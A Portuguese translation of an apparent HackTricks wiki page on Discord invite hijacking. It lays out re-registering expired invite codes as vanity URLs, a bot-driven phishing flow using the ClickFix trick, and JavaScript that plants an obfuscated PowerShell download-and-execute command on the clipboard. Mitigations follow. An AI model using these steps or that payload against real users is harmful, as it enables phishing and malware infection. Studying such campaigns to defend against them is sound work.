# <span class="translation-source-anchor" id="discord-invite-hijacking"></span>Sequestro de convites do Discord

{{#include ../../banners/hacktricks-training.md}}

O sequestro de convites do Discord explora as regras de reutilização de links personalizados: um código de convite temporário expirado, ou um código permanente excluído composto apenas por letras minúsculas e números, pode ser registrado como link personalizado em um servidor com nível 3 de impulsionamento. Um link personalizado também pode ficar disponível quando o servidor original perde o impulsionamento de nível 3; no caso de um convite temporário com letras maiúsculas, um invasor pode pré-registrar a versão em letras minúsculas do link personalizado enquanto o convite normal continua ativo, mas o redirecionamento só começa depois que esse convite expira.<sup>[[1]](#references)[[2]](#references)</sup>

## <span class="translation-source-anchor" id="invite-types-and-hijack-risk"></span>Tipos de convite e risco de sequestro

O risco observado varia conforme o tipo de convite:<sup>[[1]](#references)[[2]](#references)</sup>

| Tipo de convite           | Pode ser sequestrado? | Condição / Comentários                                                                                       |
|-----------------------|-------------|------------------------------------------------------------------------------------------------------------|
| Link de convite temporário | ✅          | Após expirar, o código fica disponível e pode ser registrado novamente como URL personalizada por um servidor com impulsionamento. |
| Link de convite permanente | ⚠️          | Se for excluído e consistir apenas em letras minúsculas e números, o código poderá ficar disponível novamente.        |
| Link personalizado    | ✅          | Se o servidor original perder o impulsionamento de nível 3, seu convite personalizado ficará disponível para um novo registro.    |

## <span class="translation-source-anchor" id="exploitation-steps"></span>Etapas de exploração

1. Reconhecimento
   - Monitore fontes públicas (fóruns, redes sociais, canais do Telegram) em busca de links de convite que correspondam ao padrão `discord.gg/{code}` ou `discord.com/invite/{code}`.<sup>[[1]](#references)</sup>
   - Colete códigos de convite de interesse (temporários ou personalizados).<sup>[[1]](#references)</sup>
2. Pré-registro
   - Crie ou use um servidor do Discord existente com privilégios de impulsionamento de nível 3.<sup>[[1]](#references)[[2]](#references)</sup>
   - Em **Configurações do servidor → URL personalizada**, tente atribuir o código de convite alvo. Se for aceito, o código ficará reservado pelo servidor malicioso.<sup>[[1]](#references)</sup>
3. Ativação do sequestro
   - No caso de convites temporários, aguarde até que o convite original expire (ou exclua-o manualmente, caso controle a origem).<sup>[[1]](#references)</sup>
   - Para códigos que contêm letras maiúsculas, a variante em minúsculas pode ser reivindicada imediatamente, embora o redirecionamento só seja ativado após a expiração.<sup>[[1]](#references)</sup>
4. Redirecionamento silencioso
   - Os usuários que acessam o link antigo são redirecionados sem interrupções para o servidor controlado pelo invasor assim que o sequestro é ativado.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="phishing-flow-via-discord-server"></span>Fluxo de phishing por meio de um servidor do Discord

1. Restrinja os canais do servidor para que apenas um canal **#verify** fique visível.<sup>[[1]](#references)</sup>
2. Implante um bot (por exemplo, **Safeguard#0786**) para solicitar que os novos usuários façam a verificação via OAuth2.<sup>[[1]](#references)</sup>
3. O bot redireciona os usuários para um site de phishing (por exemplo, `captchaguard.me`) sob o pretexto de uma etapa de CAPTCHA ou verificação.<sup>[[1]](#references)</sup>
4. Implemente o truque de UX **ClickFix** :<sup>[[1]](#references)</sup>
   - Exiba uma mensagem de CAPTCHA inválido.
   - Oriente os usuários a abrir a janela **Win+R** , colar um comando do PowerShell pré-carregado e pressionar Enter.

### <span class="translation-source-anchor" id="clickfix-clipboard-injection-example"></span>Exemplo de injeção na área de transferência com ClickFix

A campanha usou JavaScript para copiar um comando malicioso do PowerShell para a área de transferência:<sup>[[1]](#references)</sup>

```javascript
// Copy malicious PowerShell command to clipboard
const cmd = `powershell -NoExit -Command "$r='NJjeywEMXp3L3Fmcv02bj5ibpJWZ0NXYw9yL6MHc0RHa';` +
            `$u=($r[-1..-($r.Length)]-join '');` +
            `$url=[Text.Encoding]::UTF8.GetString([Convert]::FromBase64String($u));` +
            `iex (iwr -Uri $url)"`;
navigator.clipboard.writeText(cmd);
```

Essa abordagem evita downloads diretos de arquivos e aproveita elementos conhecidos da interface para reduzir a desconfiança dos usuários.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="mitigations"></span>Medidas de mitigação

- Prefira links de convite permanentes e certifique-se de que o código contenha pelo menos uma letra maiúscula; códigos permanentes excluídos que contenham letras maiúsculas não podem ser reutilizados como links personalizados.<sup>[[1]](#references)</sup>
- Altere regularmente os códigos de convite e revogue os links antigos.
- Monitore o status dos impulsos do servidor do Discord e as reivindicações de URLs personalizadas.<sup>[[1]](#references)[[2]](#references)</sup>
- Oriente os usuários a verificar a autenticidade do servidor e a evitar executar comandos colados da área de transferência.

## <span class="translation-source-anchor" id="references"></span>Referências

- [1] [Da confiança à ameaça: convites do Discord sequestrados usados para distribuir malware em várias etapas](https://research.checkpoint.com/2025/from-trust-to-threat-hijacked-discord-invites-used-for-multi-stage-malware-delivery/)
- [2] [Link de convite personalizado – Suporte do Discord](https://support.discord.com/hc/en-us/articles/115001542132-Custom-Invite-Link)

{{#include ../../banners/hacktricks-training.md}}
